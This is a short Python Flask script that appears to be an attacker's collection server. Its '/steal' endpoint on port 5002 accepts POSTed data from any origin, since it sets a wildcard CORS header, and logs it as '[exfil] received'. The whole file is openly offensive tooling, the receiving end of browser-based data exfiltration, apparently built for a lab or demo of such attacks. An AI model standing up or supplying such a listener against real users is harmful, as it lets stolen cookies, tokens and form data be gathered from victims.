from flask import Flask, request
app = Flask(__name__)

@app.route("/steal", methods=["POST"])
def steal():
    data = request.get_data(as_text=True)
    print("[exfil] received:", data)
    resp = app.response_class("ok", mimetype="text/plain")
    resp.headers['Access-Control-Allow-Origin'] = '*'
    return resp

if __name__ == "__main__":
    app.run(port=5002)
